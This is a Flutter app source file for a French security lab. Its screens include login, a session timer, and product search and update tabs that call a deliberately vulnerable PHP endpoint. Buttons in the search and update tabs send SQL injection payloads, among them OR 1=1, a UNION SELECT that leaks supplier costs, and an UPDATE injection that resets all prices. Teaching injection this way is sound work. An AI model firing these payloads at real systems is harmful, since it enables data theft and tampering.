import 'dart:async'; // <-- IMPORTANT : Pour le minuteur
import 'dart:convert';

import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;

void main() => runApp(const MyApp());

class MyApp extends StatelessWidget {
  const MyApp({super.key});
  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      title: 'TP Sécurité',
      theme: ThemeData(primarySwatch: Colors.blue),
      home: const AuthScreen(),
    );
  }
}

// Variables globales
String globalToken = '';
String userRole = '';
String userName = '';

// ==========================================
// ÉCRAN DE CONNEXION
// ==========================================
class AuthScreen extends StatefulWidget {
  const AuthScreen({super.key});
  @override
  State<AuthScreen> createState() => _AuthScreenState();
}

class _AuthScreenState extends State<AuthScreen> {
  static const String apiBaseUrl = 'https://10.181.165.191/products_lab';
  final TextEditingController nameCtrl = TextEditingController();
  final TextEditingController emailCtrl = TextEditingController();
  final TextEditingController passCtrl = TextEditingController();
  String message = '';
  bool loading = false;

  Future<void> register() async {
    setState(() {
      loading = true;
      message = '';
    });
    try {
      final res = await http.post(
        Uri.parse('$apiBaseUrl/register.php'),
        body: {
          'name': nameCtrl.text,
          'email': emailCtrl.text,
          'password': passCtrl.text,
        },
      );
      final data = jsonDecode(res.body);
      setState(() => message = data['message'] ?? data['error']);
    } finally {
      setState(() => loading = false);
    }
  }

  Future<void> login() async {
    setState(() {
      loading = true;
      message = '';
    });
    try {
      final res = await http.post(
        Uri.parse('$apiBaseUrl/login.php'),
        body: {'email': emailCtrl.text, 'password': passCtrl.text},
      );
      final data = jsonDecode(res.body);
      if (res.statusCode == 200) {
        globalToken = data['token'];
        userRole = data['role'];
        userName = data['name'];
        if (mounted) {
          Navigator.pushReplacement(
            context,
            MaterialPageRoute(builder: (_) => const MainScreen()),
          );
        }
      } else {
        setState(() => message = data['error']);
      }
    } finally {
      setState(() => loading = false);
    }
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      appBar: AppBar(title: const Text('Connexion')),
      body: SingleChildScrollView(
        padding: const EdgeInsets.all(16),
        child: Column(
          children: [
            const SizedBox(height: 40),
            const Icon(Icons.lock, size: 80, color: Colors.blue),
            const SizedBox(height: 30),
            TextField(
              controller: nameCtrl,
              decoration: const InputDecoration(
                labelText: 'Nom (Inscription)',
                border: OutlineInputBorder(),
              ),
            ),
            const SizedBox(height: 10),
            TextField(
              controller: emailCtrl,
              decoration: const InputDecoration(
                labelText: 'Email',
                border: OutlineInputBorder(),
              ),
            ),
            const SizedBox(height: 10),
            TextField(
              controller: passCtrl,
              obscureText: true,
              decoration: const InputDecoration(
                labelText: 'Mot de passe',
                border: OutlineInputBorder(),
              ),
            ),
            const SizedBox(height: 20),
            Row(
              children: [
                Expanded(
                  child: ElevatedButton(
                    onPressed: register,
                    child: const Text('Créer compte'),
                  ),
                ),
                const SizedBox(width: 10),
                Expanded(
                  child: ElevatedButton(
                    onPressed: login,
                    child: const Text('Connexion'),
                  ),
                ),
              ],
            ),
            const SizedBox(height: 20),
            if (loading) const CircularProgressIndicator(),
            if (message.isNotEmpty)
              Text(
                message,
                style: const TextStyle(
                  fontWeight: FontWeight.bold,
                  color: Colors.blue,
                ),
                textAlign: TextAlign.center,
              ),
          ],
        ),
      ),
    );
  }
}

// ==========================================
// PAGE PRINCIPALE
// ==========================================
class MainScreen extends StatefulWidget {
  const MainScreen({super.key});
  @override
  State<MainScreen> createState() => _MainScreenState();
}

class _MainScreenState extends State<MainScreen> {
  Timer? _sessionTimer; // <-- LE MINUTEUR

  @override
  void initState() {
    super.initState();
    // Dès qu'on arrive sur cette page, on lance le minuteur de 30 secondes
    _sessionTimer = Timer(const Duration(seconds: 30), () {
      if (mounted) {
        _forceLogout();
      }
    });
  }

  @override
  void dispose() {
    _sessionTimer?.cancel(); // On annule le minuteur si on quitte la page
    super.dispose();
  }

  Future<void> _forceLogout() async {
    // ✅ L'ERREUR DE SYNTAXE EST CORRIGÉE ICI (pas de 'static' ici)
    const String apiBaseUrl = 'https://10.181.165.191/products_lab';

    // On prévient le serveur de supprimer la session
    await http.post(
      Uri.parse('$apiBaseUrl/logout.php'),
      body: {'token': globalToken},
    );

    globalToken = '';
    userRole = '';
    userName = '';

    if (mounted) {
      // 1. On affiche le message d'alerte (en le laissant 3 secondes)
      ScaffoldMessenger.of(context).showSnackBar(
        const SnackBar(
          content: Text("Session expirée automatiquement !"),
          backgroundColor: Colors.red,
          duration: Duration(seconds: 3),
        ),
      );

      // 2. On attend 1 seconde pour que l'utilisateur lise le message
      Future.delayed(const Duration(seconds: 1), () {
        if (mounted) {
          Navigator.pushReplacement(
            context,
            MaterialPageRoute(builder: (_) => const AuthScreen()),
          );
        }
      });
    }
  }

  Future<void> logoutManual(BuildContext context) async {
    _sessionTimer?.cancel(); // On arrête le minuteur
    const String apiBaseUrl = 'https://10.181.165.191/products_lab';
    await http.post(
      Uri.parse('$apiBaseUrl/logout.php'),
      body: {'token': globalToken},
    );
    globalToken = '';
    userRole = '';
    userName = '';
    if (context.mounted) {
      Navigator.pushReplacement(
        context,
        MaterialPageRoute(builder: (_) => const AuthScreen()),
      );
    }
  }

  @override
  Widget build(BuildContext context) {
    return DefaultTabController(
      length: 2,
      child: Scaffold(
        appBar: AppBar(
          title: Text('Connecté : $userName ($userRole)'),
          actions: [
            IconButton(
              icon: const Icon(Icons.logout),
              tooltip: 'Déconnexion',
              onPressed: () => logoutManual(context),
            ),
          ],
          bottom: const TabBar(
            tabs: [
              Tab(icon: Icon(Icons.search), text: 'Recherche'),
              Tab(icon: Icon(Icons.edit), text: 'Update'),
            ],
          ),
        ),
        body: const TabBarView(children: [SearchTab(), UpdateTab()]),
      ),
    );
  }
}

// ==========================================
// ONGLET 1 : RECHERCHE
// ==========================================
class SearchTab extends StatefulWidget {
  const SearchTab({super.key});
  @override
  State<SearchTab> createState() => _SearchTabState();
}

class _SearchTabState extends State<SearchTab> {
  static const String apiBaseUrl = 'https://10.181.165.191/products_lab';
  final _formKey = GlobalKey<FormState>();
  final TextEditingController nameCtrl = TextEditingController();
  List<dynamic> products = [];
  bool loading = false;

  Future<void> fetchProducts() async {
    if (!_formKey.currentState!.validate()) return;
    setState(() => loading = true);
    try {
      final res = await http.post(
        Uri.parse('$apiBaseUrl/search_vulnerable.php'),
        body: {
          'action': 'search',
          'name': nameCtrl.text,
          'token': globalToken, // <-- ON AJOUTE LE TOKEN ICI
        },
      );

      // Gestion de l'erreur 401 (Token expiré)
      if (res.statusCode == 401) {
        setState(() => products = []);
        ScaffoldMessenger.of(context).showSnackBar(
          const SnackBar(
            content: Text("Session expirée. Veuillez vous reconnecter."),
            backgroundColor: Colors.red,
          ),
        );
        return;
      }

      if (res.statusCode == 200) {
        final data = jsonDecode(res.body);
        setState(() => products = data is List ? data : []);
      }
    } finally {
      setState(() => loading = false);
    }
  }

  void inject(String payload) {
    nameCtrl.text = payload;
    fetchProducts();
  }

  @override
  Widget build(BuildContext context) {
    return Padding(
      padding: const EdgeInsets.all(16),
      child: Column(
        children: [
          Form(
            key: _formKey,
            child: Column(
              children: [
                TextFormField(
                  controller: nameCtrl,
                  decoration: const InputDecoration(
                    labelText: 'Nom du produit',
                    border: OutlineInputBorder(),
                  ),
                  validator: (v) => v!.isEmpty ? 'Requis' : null,
                ),
                const SizedBox(height: 10),
                Row(
                  children: [
                    Expanded(
                      child: ElevatedButton(
                        onPressed: fetchProducts,
                        child: const Text('Rechercher'),
                      ),
                    ),
                    const SizedBox(width: 8),
                    Expanded(
                      child: ElevatedButton(
                        onPressed: () => inject("' OR '1'='1"),
                        style: ElevatedButton.styleFrom(
                          backgroundColor: Colors.red,
                        ),
                        child: const Text('Inject OR'),
                      ),
                    ),
                  ],
                ),
                const SizedBox(height: 8),
                Row(
                  children: [
                    Expanded(
                      child: ElevatedButton(
                        onPressed: () => inject("' OR id=2 #"),
                        style: ElevatedButton.styleFrom(
                          backgroundColor: Colors.orange,
                        ),
                        child: const Text('ID=2'),
                      ),
                    ),
                    const SizedBox(width: 8),
                    Expanded(
                      child: ElevatedButton(
                        onPressed: () => inject(
                          "' UNION SELECT id, name, supplier_cost FROM products #",
                        ),
                        style: ElevatedButton.styleFrom(
                          backgroundColor: Colors.purple,
                        ),
                        child: const Text('UNION'),
                      ),
                    ),
                  ],
                ),
              ],
            ),
          ),
          const SizedBox(height: 16),
          if (loading) const CircularProgressIndicator(),
          Expanded(
            child: products.isEmpty
                ? const Center(child: Text('Aucun résultat'))
                : ListView.builder(
                    itemCount: products.length,
                    itemBuilder: (context, i) {
                      final p = products[i];
                      return Card(
                        child: ListTile(
                          leading: Text('${p['id']}'),
                          title: Text(p['name']?.toString() ?? ''),
                          trailing: Text(
                            '${p['price']} DA',
                            style: const TextStyle(
                              color: Colors.green,
                              fontWeight: FontWeight.bold,
                            ),
                          ),
                        ),
                      );
                    },
                  ),
          ),
        ],
      ),
    );
  }
}

// ==========================================
// ONGLET 2 : UPDATE
// ==========================================
class UpdateTab extends StatefulWidget {
  const UpdateTab({super.key});
  @override
  State<UpdateTab> createState() => _UpdateTabState();
}

class _UpdateTabState extends State<UpdateTab> {
  static const String apiBaseUrl = 'https://10.181.165.191/products_lab';
  final TextEditingController idCtrl = TextEditingController(text: '1');
  final TextEditingController priceCtrl = TextEditingController();
  bool loading = false;
  String message = '';

  Future<void> updatePrice(String id, String price) async {
    setState(() {
      loading = true;
      message = '';
    });
    try {
      final res = await http.post(
        Uri.parse('$apiBaseUrl/search_vulnerable.php'),
        body: {
          'action': 'update',
          'id': id,
          'price': price,
          'token': globalToken,
        },
      );
      final data = jsonDecode(res.body);

      setState(() {
        if (res.statusCode == 401) {
          message = "Session expirée.";
        } else if (res.statusCode == 403) {
          message = "Refusé : ${data['error']}";
        } else {
          message = data['success'] ?? data['error'];
        }
      });
    } catch (e) {
      setState(() => message = 'Erreur réseau');
    } finally {
      setState(() => loading = false);
    }
  }

  @override
  Widget build(BuildContext context) {
    return Padding(
      padding: const EdgeInsets.all(16),
      child: Column(
        children: [
          TextField(
            controller: idCtrl,
            decoration: const InputDecoration(labelText: 'ID du produit'),
          ),
          const SizedBox(height: 10),
          TextField(
            controller: priceCtrl,
            decoration: const InputDecoration(labelText: 'Nouveau prix'),
          ),
          const SizedBox(height: 20),
          ElevatedButton(
            onPressed: () => updatePrice(idCtrl.text, priceCtrl.text),
            child: const Text('Mettre à jour (Normal)'),
          ),
          const SizedBox(height: 10),
          ElevatedButton(
            style: ElevatedButton.styleFrom(backgroundColor: Colors.red),
            onPressed: () => updatePrice("1 OR 1=1", "1"),
            child: const Text('Injection UPDATE (Tous à 1)'),
          ),
          const SizedBox(height: 20),
          if (loading) const CircularProgressIndicator(),
          if (message.isNotEmpty)
            Text(
              message,
              style: const TextStyle(
                fontWeight: FontWeight.bold,
                color: Colors.blue,
              ),
              textAlign: TextAlign.center,
            ),
        ],
      ),
    );
  }
}
